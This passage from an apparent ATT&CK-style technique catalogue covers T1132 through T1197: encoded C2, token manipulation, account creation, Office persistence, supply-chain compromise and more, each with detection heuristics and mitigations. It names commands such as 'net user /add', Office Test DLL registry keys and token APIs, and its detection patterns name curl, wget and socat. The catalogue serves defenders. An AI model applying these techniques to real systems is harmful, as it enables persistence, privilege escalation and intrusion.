Adversaries may encode data with a standard data encoding system to make the content of command and control traffic more difficult to detect. Command and control (C2) information can be encoded using a standard data encoding system that adheres to existing protocol specifications. Common data encoding schemes include ASCII, Unicode, hexadecimal, Base64, and MIME. Some data encoding systems may also result in data compression, such as gzip.
Detect: Shell/utility (base64, xxd -p, od, openssl enc -base64, python/perl base64 libraries) encodes data → subsequent outbound connections (curl/wget/bash TCP, socat, python requests) with high asymmetry or Base64/MIME blobs in HTTP/DNS payloads.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
Read more: https://attack.mitre.org/techniques/T1132/001

## T1132.002: Data Encoding: Non-Standard Encoding
names: t1132.002; non-standard encoding
Tactic: command and control
Adversaries may encode data with a non-standard data encoding system to make the content of command and control traffic more difficult to detect. Command and control (C2) information can be encoded using a non-standard data encoding system that diverges from existing protocol specifications. Non-standard data encoding schemes may be based on or related to standard data encoding schemes, such as a modified Base64 encoding for the message body of an HTTP request.
Detect: Shell scripts or binaries implement custom mapping tables (tr/sed/awk/golang/rust/python encode loops), or emit long high-entropy tokens that fail Base64/Hex validation → correlated with egress showing asymmetric flow, protocol-mismatch payloads, or DNS/HTTP bodies containing low-diversity-but-long custom alphabets.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
Read more: https://attack.mitre.org/techniques/T1132/002

## T1133: External Remote Services
names: t1133; external remote services
Tactic: persistence, initial access
Adversaries may leverage external-facing remote services to initially access and/or persist within a network. Remote services such as VPNs, Citrix, and other access mechanisms allow users to connect to internal enterprise network resources from external locations. There are often remote service gateways that manage connections and credential authentication for these services. Services such as Windows Remote Management and VNC can also be used externally.
Access to Valid Accounts to use the service is often a requirement, which could be obtained through credential pharming or by obtaining the credentials from users after compromising the enterprise network. Access to remote services may be used as a redundant or persistent access mechanism during an operation.
Detect: Repeated SSH, VPN, or RDP gateway authentication attempts from external IPs → subsequent successful logon → remote shell or lateral movement activity (e.g., scp/sftp).
Prevent:
- Restrict Web-Based Content: Restrict all traffic to and from public Tor nodes.
- Network Segmentation: Deny direct remote access to internal systems through the use of network proxies, gateways, and firewalls.
- Disable or Remove Feature or Program: Disable or block remotely available services that may be unnecessary.
- Limit Access to Resource Over Network: Limit access to remote services through centrally managed concentrators such as VPNs and other managed remote access systems.
Read more: https://attack.mitre.org/techniques/T1133

## T1134: Access Token Manipulation
names: t1134; access token manipulation
Tactic: stealth, privilege escalation
Adversaries may modify access tokens to operate under a different user or system security context to perform actions and bypass access controls. Windows uses access tokens to determine the ownership of a running process. A user can manipulate access tokens to make a running process appear as though it is the child of a different process or belongs to someone other than the user that started the process. When this occurs, the process also takes on the security context associated with the new token.
Detect: Detection of suspicious token manipulation chains: use of token-related APIs (e.g., LogonUser, DuplicateTokenEx) or commands (runas) → spawning of a new process under a different security context (e.g., SYSTEM) → mismatched parent-child process lineage or anomalies in Event Tracing for Windows (ETW) token/PPID data → abnormal lateral or privilege escalation activity.
Prevent:
- User Account Management: An adversary must already have administrator level access on the local system to make full use of this technique; be sure to restrict users and accounts to the least privileges they require.
- Privileged Account Management: Limit permissions so that users and user groups cannot create tokens.
Read more: https://attack.mitre.org/techniques/T1134

## T1134.001: Access Token Manipulation: Token Impersonation/Theft
names: t1134.001; token impersonation/theft
Tactic: stealth, privilege escalation
Adversaries may duplicate then impersonate another user's existing token to escalate privileges and bypass access controls. For example, an adversary can duplicate an existing token using DuplicateToken or DuplicateTokenEx. The token can then be used with ImpersonateLoggedOnUser to allow the calling thread to impersonate a logged on user's security context, or with SetThreadToken to assign the impersonated token to a thread.
An adversary may perform Token Impersonation/Theft when they have a specific, existing process they want to assign the duplicated token to. For example, this may be useful for when the target user has a non-network logon session on the system.
Detect: Detection of token duplication and impersonation attempts by correlating suspicious command-line executions (e.g., runas) with API calls to DuplicateToken, DuplicateTokenEx, ImpersonateLoggedOnUser, or SetThreadToken.
Prevent:
- User Account Management: An adversary must already have administrator level access on the local system to make full use of this technique; be sure to restrict users and accounts to the least privileges they require.
- Privileged Account Management: Limit permissions so that users and user groups cannot create tokens.
Read more: https://attack.mitre.org/techniques/T1134/001

## T1134.002: Access Token Manipulation: Create Process with Token
names: t1134.002; create process with token
Tactic: stealth, privilege escalation
Adversaries may create a new process with an existing token to escalate privileges and bypass access controls. Processes can be created with the token and resulting security context of another user using features such as CreateProcessWithTokenW and runas.
Creating processes with a token not associated with the current user may require the credentials of the target user, specific privileges to impersonate that user, or access to the token to be used. For example, the token could be duplicated via Token Impersonation/Theft or created via Make and Impersonate Token before being used to create a process.
While this technique is distinct from Token Impersonation/Theft, the techniques can be used in conjunction where a token is duplicated and then used to create a new process.
Detect: A process (often after stealing/creating a token) calls CreateProcessWithTokenW/CreateProcessAsUserW or uses runas to spawn a **new** process whose security context (SID/LogonId/IntegrityLevel) differs from its parent.
Prevent:
- Privileged Account Management: Limit permissions so that users and user groups cannot create tokens.
- User Account Management: An adversary must already have administrator level access on the local system to make full use of this technique; be sure to restrict users and accounts to the least privileges they require.
Read more: https://attack.mitre.org/techniques/T1134/002

## T1134.003: Access Token Manipulation: Make and Impersonate Token
names: t1134.003; make and impersonate token
Tactic: stealth, privilege escalation
Adversaries may make new tokens and impersonate users to escalate privileges and bypass access controls. For example, if an adversary has a username and password but the user is not logged onto the system the adversary can then create a logon session for the user using the LogonUser function. The function will return a copy of the new session's access token and the adversary can use SetThreadToken to assign the token to a thread.
This behavior is distinct from Token Impersonation/Theft in that this refers to creating a new user token instead of stealing or duplicating an existing one.
Detect: A process creates a brand‑new logon session/token (LogonUser*/LsaLogonUser) and then assigns/impersonates it (SetThreadToken/ImpersonateLoggedOnUser) to run actions under that freshly created security context.
Prevent:
- Privileged Account Management: Limit permissions so that users and user groups cannot create tokens.
- User Account Management: An adversary must already have administrator level access on the local system to make full use of this technique; be sure to restrict users and accounts to the least privileges they require.
Read more: https://attack.mitre.org/techniques/T1134/003

## T1134.004: Access Token Manipulation: Parent PID Spoofing
names: t1134.004; parent pid spoofing
Tactic: stealth, privilege escalation
Adversaries may spoof the parent process identifier (PPID) of a new process to evade process-monitoring defenses or to elevate privileges. New processes are typically spawned directly from their parent, or calling, process unless explicitly specified. One way of explicitly assigning the PPID of a new process is via the CreateProcess API call, which supports a parameter that defines the PPID to use. This functionality is used by Windows features such as User Account Control (UAC) to correctly set the PPID after a requested elevated process is spawned by SYSTEM (typically via svchost.exe or consent.exe) rather than the current user context.
Detect: A process explicitly forges its parent using EXTENDED_STARTUPINFO + PROC_THREAD_ATTRIBUTE_PARENT_PROCESS (UpdateProcThreadAttribute → CreateProcessA/W/CreateProcessAsUserW) or other Native API paths, resulting in **mismatched/implausible lineage** across ETW EventHeader ProcessId, Security 4688 Creator Process ID/Name, and sysmon ParentProcessGuid.
Read more: https://attack.mitre.org/techniques/T1134/004

## T1134.005: Access Token Manipulation: SID-History Injection
names: t1134.005; sid-history injection
Tactic: stealth, privilege escalation
Adversaries may use SID-History Injection to escalate privileges and bypass access controls. The Windows security identifier (SID) is a unique value that identifies a user or group account. SIDs are used by Windows security in both security descriptors and access tokens. An account can hold additional SIDs in the SID-History Active Directory attribute, allowing inter-operable account migration between domains (e.g., all values in SID-History are included in access tokens).
Detect: Detection of unauthorized modification of Active Directory SID-History attributes to escalate privileges.
Prevent:
- Active Directory Configuration: Clean up SID-History attributes after legitimate account migration is complete.
Read more: https://attack.mitre.org/techniques/T1134/005

## T1135: Network Share Discovery
names: t1135; network share discovery
Tactic: discovery
Adversaries may look for folders and drives shared on remote systems as a means of identifying sources of information to gather as a precursor for Collection and to identify potential systems of interest for Lateral Movement. Networks often contain shared network drives and folders that enable users to access file directories on various systems across a network.
File sharing over a Windows network occurs over the SMB protocol. Net can be used to query a remote system for available shared drives using the net view \\\\remotesystem command. It can also be used to query shared drives on the local system using net share. For macOS, the sharing -l command lists all shared points used for smb services.
Detect: CLI tools (smbclient -L, smbmap, rpcclient, nmblookup) or custom scripts enumerate SMB shares on many internal hosts → corresponding SMB connections (445/139) captured by Zeek/Netflow within a short window.
Prevent:
- Operating System Configuration: Enable Windows Group Policy “Do Not Allow Anonymous Enumeration of SAM Accounts and Shares” security setting to limit users who can enumerate network shares.
Read more: https://attack.mitre.org/techniques/T1135

## T1136: Create Account
names: t1136; create account
Tactic: persistence
Adversaries may create an account to maintain access to victim systems. With a sufficient level of access, creating such accounts may be used to establish secondary credentialed access that does not require persistent remote access tools to be deployed on the system.
Accounts may be created on the local system or within a domain or cloud tenant. In cloud environments, adversaries may create accounts that only have access to specific services, which can reduce the chance of detection.
Detect: Adversary invokes 'useradd', 'adduser', or equivalent system commands or scripts to create local users.
Prevent:
- Network Segmentation: Configure access controls and firewalls to limit access to domain controllers and systems used to create and manage accounts.
- Operating System Configuration: Protect domain controllers by ensuring proper security configuration for critical servers.
- Multi-factor Authentication: Use multi-factor authentication for user and privileged accounts.
- Privileged Account Management: Limit the number of accounts with permissions to create other accounts.
Read more: https://attack.mitre.org/techniques/T1136

## T1136.001: Create Account: Local Account
names: t1136.001; local account
Tactic: persistence
Adversaries may create a local account to maintain access to victim systems. Local accounts are those configured by an organization for use by users, remote support, services, or for administration on a single system or service.
For example, with a sufficient level of access, the Windows net user /add command can be used to create a local account. In Linux, the useradd command can be used, while on macOS systems, the dscl -create command can be used. Local accounts may also be added to network devices, often via common Network Device CLI commands such as username, to ESXi servers via esxcli system account add, or to Kubernetes clusters using the kubectl utility.
Detect: Local user accounts are created via binaries like 'useradd', 'adduser', or by editing passwd/shadow.
Prevent:
- Multi-factor Authentication: Use multi-factor authentication for user and privileged accounts.
- Privileged Account Management: Limit the number of accounts permitted to create other accounts.
Read more: https://attack.mitre.org/techniques/T1136/001

## T1136.002: Create Account: Domain Account
names: t1136.002; domain account
Tactic: persistence
Adversaries may create a domain account to maintain access to victim systems. Domain accounts are those managed by Active Directory Domain Services where access and permissions are configured across systems and services that are part of that domain. Domain accounts can cover user, administrator, and service accounts. With a sufficient level of access, the net user /add /domain command can be used to create a domain account.
Such accounts may be used to establish secondary credentialed access that does not require persistent remote access tools to be deployed on the system.
Detect: Adversary with access to domain management tools (e.g., realmd, samba-tool, ldapmodify) creates a new domain user via command-line utilities.
Prevent:
- Multi-factor Authentication: Use multi-factor authentication for user and privileged accounts.
- Operating System Configuration: Protect domain controllers by ensuring proper security configuration for critical servers.
- Network Segmentation: Configure access controls and firewalls to limit access to domain controllers and systems used to create and manage accounts.
- Privileged Account Management: Limit the number of accounts with permissions to create other accounts.
Read more: https://attack.mitre.org/techniques/T1136/002

## T1136.003: Create Account: Cloud Account
names: t1136.003; cloud account
Tactic: persistence
Adversaries may create a cloud account to maintain access to victim systems. With a sufficient level of access, such accounts may be used to establish secondary credentialed access that does not require persistent remote access tools to be deployed on the system.
Detect: Adversaries create user accounts via identity provider APIs or admin portals (e.g., Azure AD, Okta).
Prevent:
- Network Segmentation: Configure access controls and firewalls to limit access to critical systems and domain controllers.
- Multi-factor Authentication: Use multi-factor authentication for user and privileged accounts.
- Privileged Account Management: Limit the number of accounts with permissions to create other accounts.
Read more: https://attack.mitre.org/techniques/T1136/003

## T1137: Office Application Startup
names: t1137; office application startup
Tactic: persistence
Adversaries may leverage Microsoft Office-based applications for persistence between startups. Microsoft Office is a fairly common application suite on Windows-based operating systems within an enterprise network. There are multiple mechanisms that can be used with Office for persistence when an Office-based application is started; this can include the use of Office Template Macros and add-ins.
A variety of features have been discovered in Outlook that can be abused to obtain persistence, such as Outlook rules, forms, and Home Page. These persistence mechanisms can work within Outlook or be used through Office 365.
Detect: Office-based persistence via Office template macros, Outlook forms/rules/homepage, or registry-persistent scripts.
Prevent:
- Disable or Remove Feature or Program: Follow Office macro security best practices suitable for your environment.
- Behavior Prevention on Endpoint: On Windows 10, enable Attack Surface Reduction (ASR) rules to prevent Office applications from creating child processes and from writing potentially malicious executable content to disk.
- Update Software: For the Outlook methods, blocking macros may be ineffective as the Visual Basic engine used for these features is separate from the macro scripting engine.
- Software Configuration: For the Office Test method, create the Registry key used to execute it and set the permissions to "Read Control" to prevent easy access to the key without administrator permissions or requiring Privilege Escalation.
Read more: https://attack.mitre.org/techniques/T1137

## T1137.001: Office Application Startup: Office Template Macros
names: t1137.001; office template macros
Tactic: persistence
Adversaries may abuse Microsoft Office templates to obtain persistence on a compromised system. Microsoft Office contains templates that are part of common Office applications and are used to customize styles. The base templates within the application are used each time an application starts.
Office Visual Basic for Applications (VBA) macros can be inserted into the base template and used to execute code when the respective Office application starts in order to obtain persistence. Examples for both Word and Excel have been discovered and published. By default, Word has a Normal.dotm template created that can be modified to include a malicious macro. Excel does not have a template file created by default, but one can be added that will automatically be loaded. Shared templates may also be stored and pulled from remote locations.
Word Normal.dotm location:<br>
Detect: Adversaries inject VBA macros into Office templates such as Normal.dotm or Personal.xlsb or redirect Office template load path via registry key (GlobalDotName) to gain persistence.
Prevent:
- Behavior Prevention on Endpoint: On Windows 10, enable Attack Surface Reduction (ASR) rules to prevent Office applications from creating child processes and from writing potentially malicious executable content to disk.
- Disable or Remove Feature or Program: Follow Office macro security best practices suitable for your environment.
Read more: https://attack.mitre.org/techniques/T1137/001

## T1137.002: Office Application Startup: Office Test
names: t1137.002; office test
Tactic: persistence
Adversaries may abuse the Microsoft Office "Office Test" Registry key to obtain persistence on a compromised system. An Office Test Registry location exists that allows a user to specify an arbitrary DLL that will be executed every time an Office application is started. This Registry key is thought to be used by Microsoft to load DLLs for testing and debugging purposes while developing Office applications. This Registry key is not created by default during an Office installation.
There exist user and global Registry keys for the Office Test feature, such as:
* HKEY_CURRENT_USER\Software\Microsoft\Office test\Special\Perf
* HKEY_LOCAL_MACHINE\Software\Microsoft\Office test\Special\Perf
Adversaries may add this Registry key and specify a malicious DLL that will be executed whenever an Office application, such as Word or Excel, is started.
Detect: Adversaries create the 'Office Test\Special\Perf' registry key and specify a malicious DLL path that is auto-loaded when an Office application starts.
Prevent:
- Software Configuration: Create the Registry key used to execute it and set the permissions to "Read Control" to prevent easy access to the key without administrator permissions or requiring Privilege Escalation.
- Behavior Prevention on Endpoint: On Windows 10, enable Attack Surface Reduction (ASR) rules to prevent Office applications from creating child processes and from writing potentially malicious executable content to disk.
Read more: https://attack.mitre.org/techniques/T1137/002

## T1137.003: Office Application Startup: Outlook Forms
names: t1137.003; outlook forms
Tactic: persistence
Adversaries may abuse Microsoft Outlook forms to obtain persistence on a compromised system. Outlook forms are used as templates for presentation and functionality in Outlook messages. Custom Outlook forms can be created that will execute code when a specifically crafted email is sent by an adversary utilizing the same custom Outlook form.
Once malicious forms have been added to the user’s mailbox, they will be loaded when Outlook is started. Malicious forms will execute when an adversary sends a specifically crafted email to the user.
Detect: Adversary uses a tool like Ruler to insert a malicious custom form into the user's Outlook mailbox.
Prevent:
- Update Software: For the Outlook methods, blocking macros may be ineffective as the Visual Basic engine used for these features is separate from the macro scripting engine.
- Behavior Prevention on Endpoint: On Windows 10, enable Attack Surface Reduction (ASR) rules to prevent Office applications from creating child processes and from writing potentially malicious executable content to disk.
Read more: https://attack.mitre.org/techniques/T1137/003

## T1137.004: Office Application Startup: Outlook Home Page
names: t1137.004; outlook home page
Tactic: persistence
Adversaries may abuse Microsoft Outlook's Home Page feature to obtain persistence on a compromised system. Outlook Home Page is a legacy feature used to customize the presentation of Outlook folders. This feature allows for an internal or external URL to be loaded and presented whenever a folder is opened. A malicious HTML page can be crafted that will execute code when loaded by Outlook Home Page.
Once malicious home pages have been added to the user’s mailbox, they will be loaded when Outlook is started. Malicious Home Pages will execute when the right Outlook folder is loaded/reloaded.
Detect: Adversary uses a tool like Ruler to configure a malicious Outlook folder Home Page that loads a remote or embedded HTML payload upon folder interaction.
Prevent:
- Update Software: For the Outlook methods, blocking macros may be ineffective as the Visual Basic engine used for these features is separate from the macro scripting engine.
- Behavior Prevention on Endpoint: On Windows 10, enable Attack Surface Reduction (ASR) rules to prevent Office applications from creating child processes and from writing potentially malicious executable content to disk.
Read more: https://attack.mitre.org/techniques/T1137/004

## T1137.005: Office Application Startup: Outlook Rules
names: t1137.005; outlook rules
Tactic: persistence
Adversaries may abuse Microsoft Outlook rules to obtain persistence on a compromised system. Outlook rules allow a user to define automated behavior to manage email messages. A benign rule might, for example, automatically move an email to a particular folder in Outlook if it contains specific words from a specific sender. Malicious Outlook rules can be created that can trigger code execution when an adversary sends a specifically crafted email to that user.
Once malicious rules have been added to the user’s mailbox, they will be loaded when Outlook is started. Malicious rules will execute when an adversary sends a specifically crafted email to the user.
Detect: Adversary uses a tool like Ruler or MFCMapi to create a malicious Outlook rule that triggers execution upon receipt of a crafted email.
Prevent:
- Update Software: For the Outlook methods, blocking macros may be ineffective as the Visual Basic engine used for these features is separate from the macro scripting engine.
- Behavior Prevention on Endpoint: On Windows 10, enable Attack Surface Reduction (ASR) rules to prevent Office applications from creating child processes and from writing potentially malicious executable content to disk.
Read more: https://attack.mitre.org/techniques/T1137/005

## T1137.006: Office Application Startup: Add-ins
names: t1137.006
Tactic: persistence
Adversaries may abuse Microsoft Office add-ins to obtain persistence on a compromised system. Office add-ins can be used to add functionality to Office programs. There are different types of add-ins that can be used by the various Office products; including Word/Excel add-in Libraries (WLL/XLL), VBA add-ins, Office Component Object Model (COM) add-ins, automation add-ins, VBA Editor (VBE), Visual Studio Tools for Office (VSTO) add-ins, and Outlook add-ins.
Add-ins can be used to obtain persistence because they can be set to execute code when an Office application starts.
Detect: An adversary writes or drops a malicious Office Add-in (e.g., WLL, XLL, COM) to a trusted directory or modifies registry keys to load malicious add-ins on Office application launch.
Prevent:
- Behavior Prevention on Endpoint: On Windows 10, enable Attack Surface Reduction (ASR) rules to prevent Office applications from creating child processes and from writing potentially malicious executable content to disk.
Read more: https://attack.mitre.org/techniques/T1137/006

## T1140: Deobfuscate/Decode Files or Information
names: t1140; deobfuscate/decode files or information
Tactic: stealth
Adversaries may use Obfuscated Files or Information to hide artifacts of an intrusion from analysis. They may require separate mechanisms to decode or deobfuscate that information depending on how they intend to use it. Methods for doing that include built-in functionality of malware or by using utilities present on the system.
One such example is the use of certutil to decode a remote access tool portable executable file that has been hidden inside a certificate file. Another example is using the Windows copy /b or type command to reassemble binary fragments into a malicious payload.
Sometimes a user's action may be required to open it for deobfuscation or decryption as part of User Execution. The user may also be required to input a password to open a password protected compressed/encrypted file that was provided by the adversary.
Detect: The adversary uses native utilities like base64, gzip, tar, or openssl to decode, decompress, or decrypt files that were previously staged or downloaded.
Read more: https://attack.mitre.org/techniques/T1140

## T1176: Software Extensions
names: t1176; software extensions
Tactic: persistence
Adversaries may abuse software extensions to establish persistent access to victim systems. Software extensions are modular components that enhance or customize the functionality of software applications, including web browsers, Integrated Development Environments (IDEs), and other platforms. Extensions are typically installed via official marketplaces, app stores, or manually loaded by users, and they often inherit the permissions and access levels of the host application.
Detect: Manual or script-based installation of extension-like modules into browser config directories or IDE plugin paths, followed by suspicious network activity
Prevent:
- Limit Software Installation: Only install extensions from trusted sources that can be verified.
- Audit: Ensure extensions that are installed are the intended ones, as many malicious extensions may masquerade as legitimate ones.
- User Training: Train users to minimize extension use, and to only install trusted extensions.
- Update Software: Ensure operating systems and software are using the most current version.
Read more: https://attack.mitre.org/techniques/T1176

## T1176.001: Software Extensions: Browser Extensions
names: t1176.001; browser extensions
Tactic: persistence
Adversaries may abuse internet browser extensions to establish persistent access to victim systems. Browser extensions or plugins are small programs that can add functionality to and customize aspects of internet browsers. They can be installed directly via a local file or custom URL or through a browser's app store - an official online platform where users can browse, install, and manage extensions for a specific web browser. Extensions generally inherit the web browser's permissions previously granted.
Detect: Manual or scripted installation of Chrome extensions using user scripts or config files, followed by unexpected network connections from browser processes.
Prevent:
- Limit Software Installation: Only install browser extensions from trusted sources that can be verified.
- Audit: Ensure extensions that are installed are the intended ones, as many malicious extensions will masquerade as legitimate ones.
- Update Software: Ensure operating systems and browsers are using the most current version.
- User Training: Close out all browser sessions when finished using them to prevent any potentially malicious extensions from continuing to run.
Read more: https://attack.mitre.org/techniques/T1176/001

## T1176.002: Software Extensions: IDE Extensions
names: t1176.002; ide extensions
Tactic: persistence
Adversaries may abuse an integrated development environment (IDE) extension to establish persistent access to victim systems. IDEs such as Visual Studio Code, IntelliJ IDEA, and Eclipse support extensions - software components that add features like code linting, auto-completion, task automation, or integration with tools like Git and Docker. A malicious extension can be installed through an extension marketplace (i.e., Compromise Software Dependencies and Development Tools) or side-loaded directly into the IDE.
In addition to installing malicious extensions, adversaries may also leverage benign ones. For example, adversaries may establish persistent SSH tunnels via the use of the VSCode Remote SSH extension (i.e., IDE Tunneling).
Detect: Adversary installs or abuses IDE extensions via CLI or direct write to profile directories and then communicates with marketplaces or remote tunnel services.
Prevent:
- Execution Prevention: Set an IDE extension allow or deny list as appropriate for your security policy.
- Update Software: Ensure operating systems and IDEs are using the most current version.
- Audit: Ensure extensions that are installed are the intended ones, as many malicious extensions may masquerade as legitimate ones.
- Limit Software Installation: Only install IDE extensions from trusted sources that can be verified.
Read more: https://attack.mitre.org/techniques/T1176/002

## T1185: Browser Session Hijacking
names: t1185; browser session hijacking
Tactic: collection
Adversaries may take advantage of security vulnerabilities and inherent functionality in browser software to change content, modify user-behaviors, and intercept information as part of various browser session hijacking techniques.
A specific example is when an adversary injects software into a browser that allows them to inherit cookies, HTTP sessions, and SSL client certificates of a user then use the browser as a way to pivot into an authenticated intranet. Executing browser-based behaviors such as pivoting may require specific process permissions, such as SeDebugPrivilege and/or high-integrity/administrator rights.
Detect: Adversary gains high integrity or special privileges (e.g., SeDebugPrivilege), locates a running browser process, opens it with write/inject rights, and modifies it (e.g., CreateRemoteThread / DLL load) to inherit cookies/tokens or establish a browser pivot.
Prevent:
- User Training: Close all browser sessions regularly and when they are no longer needed.
- User Account Management: Since browser pivoting requires a high integrity process to launch from, restricting user permissions and addressing Privilege Escalation and Bypass User Account Control opportunities can limit the exposure to this technique.
Read more: https://attack.mitre.org/techniques/T1185

## T1187: Forced Authentication
names: t1187; forced authentication
Tactic: credential access
Adversaries may gather credential material by invoking or forcing a user to automatically provide authentication information through a mechanism in which they can intercept that information.
The Server Message Block (SMB) protocol is commonly used in Windows networks for authentication and communication between systems for access to resources and file sharing. When a Windows system attempts to connect to an SMB resource it will automatically attempt to authenticate and send credential information for the current user to the remote system. This behavior is typical in enterprise environments so that users do not need to enter credentials to access network resources.
Web Distributed Authoring and Versioning (WebDAV) is also typically used by Windows systems as a backup protocol when SMB is blocked or fails. WebDAV is an extension of HTTP and will typically operate over TCP ports 80 and 443.
Detect: Adversary stages a lure that references a remote resource (e.g., LNK/SCF/Office template).
Prevent:
- Password Policies: Use strong passwords to increase the difficulty of credential hashes from being cracked if they are obtained.
- Filter Network Traffic: Block SMB traffic from exiting an enterprise network with egress filtering or by blocking TCP ports 139, 445 and UDP port 137.
Read more: https://attack.mitre.org/techniques/T1187

## T1189: Drive-by Compromise
names: t1189; drive-by compromise
Tactic: initial access
Adversaries may gain access to a system through a user visiting a website over the normal course of browsing. Multiple ways of delivering exploit code to a browser exist (i.e., Drive-by Target), including:
* A legitimate website is compromised, allowing adversaries to inject malicious code
* Script files served to a legitimate website from a publicly writeable cloud storage bucket are modified by an adversary
* Malicious ads are paid for and served through legitimate ad providers (i.e., Malvertising)
* Built-in web application interfaces that allow user-controllable content are leveraged for the insertion of malicious scripts or iFrames (e.g., cross-site scripting)
Detect: Correlated evidence of browser or webview fetches to uncommon domains or mutated JS resources (proxy/NGFW logs + Zeek/HTTP logs) followed by unexpected interpreters or script engines executing (python, ruby, sh) spawned from browser processes or user sessions, rapid on-disk staging in /tmp, and outbound connections that deviate from baseline.
Prevent:
- Exploit Protection: Security applications that look for behavior used during exploitation such as Windows Defender Exploit Guard (WDEG) and the Enhanced Mitigation Experience Toolkit (EMET) can be used to mitigate some exploitation behavior.
- Update Software: Ensuring that all browsers and plugins are kept updated can help prevent the exploit phase of this technique.
- Application Isolation and Sandboxing: Browser sandboxes can be used to mitigate some of the impact of exploitation, but sandbox escapes may still exist.
- Restrict Web-Based Content: Adblockers can help prevent malicious code served through ads from executing in the first place.
Read more: https://attack.mitre.org/techniques/T1189

## T1190: Exploit Public-Facing Application
names: t1190; exploit public-facing application
Tactic: initial access
Adversaries may attempt to exploit a weakness in an Internet-facing host or system to initially access a network. The weakness in the system can be a software bug, a temporary glitch, or a misconfiguration.
Exploited applications are often websites/web servers, but can also include databases (like SQL), standard services (like SMB or SSH), network device administration and management protocols (like SNMP and Smart Install), and any other system with Internet-accessible open sockets. On ESXi infrastructure, adversaries may exploit exposed OpenSLP services; they may alternatively exploit exposed VMware vCenter servers. Depending on the flaw being exploited, this may also involve Exploitation for Stealth or Exploitation for Client Execution.
Detect: Adversary exploits Apache/Nginx/app servers.
Prevent:
- Application Isolation and Sandboxing: Application isolation will limit what other processes and system features the exploited target can access.
- Filter Network Traffic: Restrict outbound network traffic from public-facing servers to prevent unauthorized connections from initiating communications with attacker-controlled infrastructure.
- Network Segmentation: Segment externally facing servers and services from the rest of the network with a DMZ or on separate hosting infrastructure.
- Vulnerability Scanning: Regularly scan externally facing systems for vulnerabilities and establish procedures to rapidly patch systems when critical vulnerabilities are discovered through scanning and through public disclosure.
Read more: https://attack.mitre.org/techniques/T1190

## T1195: Supply Chain Compromise
names: t1195; supply chain compromise
Tactic: initial access
Adversaries may manipulate products or product delivery mechanisms prior to receipt by a final consumer for the purpose of data or system compromise.
Supply chain compromise can take place at any stage of the supply chain including:
* Manipulation of development tools
* Manipulation of a development environment
* Manipulation of source code repositories (public or private)
* Manipulation of source code in open-source dependencies
* Manipulation of software update/distribution mechanisms
* Compromised/infected system images (removable media infected at the factory)
* Replacement of legitimate software with modified versions
* Sales of modified/counterfeit products to legitimate distributors
* Shipment interdiction
Detect: 1) Package manager or curl/wget installs/upgrades from non-approved repos or unsigned packages; 2) new ELF written into PATH directories or replacement of existing binaries/libraries; 3) first run leads to unexpected child processes or outbound connections.
Prevent:
- Boot Integrity: Use secure methods to boot a system and verify the integrity of the operating system and loading mechanisms.
- Application Developer Guidance: Application developers should be cautious when selecting third-party libraries to integrate into their application.
- Update Software: A patch management process should be implemented to check unused dependencies, unmaintained and/or previously vulnerable dependencies, unnecessary features, components, files, and documentation.
- User Account Management: Implement robust user account management practices to limit permissions associated with software execution.
Read more: https://attack.mitre.org/techniques/T1195

## T1195.001: Supply Chain Compromise: Compromise Software Dependencies and Development Tools
names: t1195.001; compromise software dependencies and development tools
Tactic: initial access
Adversaries may manipulate software dependencies and development tools prior to receipt by a final consumer for the purpose of data or system compromise. Applications often depend on external software to function properly. Popular open source projects that are used as dependencies in many applications, such as pip and NPM packages, may be targeted as a means to add malicious code to users of the dependency. This may also include abandoned packages, which in some cases could be re-registered by threat actors after being removed by the original owner. Adversaries may also employ "typosquatting" or name-confusion by choosing names similar to existing popular libraries or packages in order to deceive a user.
Detect: Developer or CI invokes package managers/compilers (apt/yum + build-essential, npm/yarn/pnpm, pip/pip3, gem, cargo, go, maven/gradle).
Prevent:
- Limit Software Installation: Where possible, consider requiring developers to pull from internal repositories containing verified and approved packages rather than from external ones.
- Vulnerability Scanning: Continuous monitoring of vulnerability sources and the use of automatic and manual code review tools should also be implemented as well.
- Update Software: A patch management process should be implemented to check unused dependencies, unmaintained and/or previously vulnerable dependencies, unnecessary features, components, files, and documentation.
- Application Developer Guidance: Application developers should be cautious when selecting third-party libraries to integrate into their application.
Read more: https://attack.mitre.org/techniques/T1195/001

## T1195.002: Supply Chain Compromise: Compromise Software Supply Chain
names: t1195.002; compromise software supply chain
Tactic: initial access
Adversaries may manipulate application software prior to receipt by a final consumer for the purpose of data or system compromise. Supply chain compromise of software can take place in a number of ways, including manipulation of the application source code, manipulation of the update/distribution mechanism for that software, or replacing compiled releases with a modified version.
Targeting may be specific to a desired victim set or may be distributed to a broad set of consumers but only move on to additional tactics on specific victims.
Detect: A compromised package/update (deb/rpm/tarball/AppImage/vendor updater) is installed, writing/overwriting files in /usr/local/bin, /usr/bin, /opt, or ~/.local; first run executes unexpected shells/curl/wget and connects to unapproved hosts.
Prevent:
- Update Software: A patch management process should be implemented to check unused applications, unmaintained and/or previously vulnerable software, unnecessary features, components, files, and documentation.
- Vulnerability Scanning: Continuous monitoring of vulnerability sources and the use of automatic and manual code review tools should also be implemented as well.
Read more: https://attack.mitre.org/techniques/T1195/002

## T1195.003: Supply Chain Compromise: Compromise Hardware Supply Chain
names: t1195.003; compromise hardware supply chain
Tactic: initial access
Adversaries may manipulate hardware components in products prior to receipt by a final consumer for the purpose of data or system compromise. By modifying hardware or firmware in the supply chain, adversaries can insert a backdoor into consumer networks that may be difficult to detect and give the adversary a high degree of control over the system. Hardware backdoors may be inserted into various devices, such as servers, workstations, network infrastructure, or peripherals.
Detect: Monitors for hardware or firmware tampering by correlating system boot logs, hardware inventory changes, and secure boot/firmware verification failures.
Prevent:
- Boot Integrity: Use Trusted Platform Module technology and a secure or trusted boot process to prevent system integrity from being compromised.
Read more: https://attack.mitre.org/techniques/T1195/003

## T1197: BITS Jobs
names: t1197; bits jobs
Tactic: stealth, persistence, execution
Adversaries may abuse BITS jobs to persistently execute code and perform various background tasks. Windows Background Intelligent Transfer Service (BITS) is a low-bandwidth, asynchronous file transfer mechanism exposed through Component Object Model (COM). BITS is commonly used by updaters, messengers, and other applications preferred to operate in the background (using available idle bandwidth) without interrupting other networked applications. File transfer tasks are implemented as BITS jobs, which contain a queue of one or more file operations.
The interface to create and manage BITS jobs is accessible through PowerShell and the BITSAdmin tool.
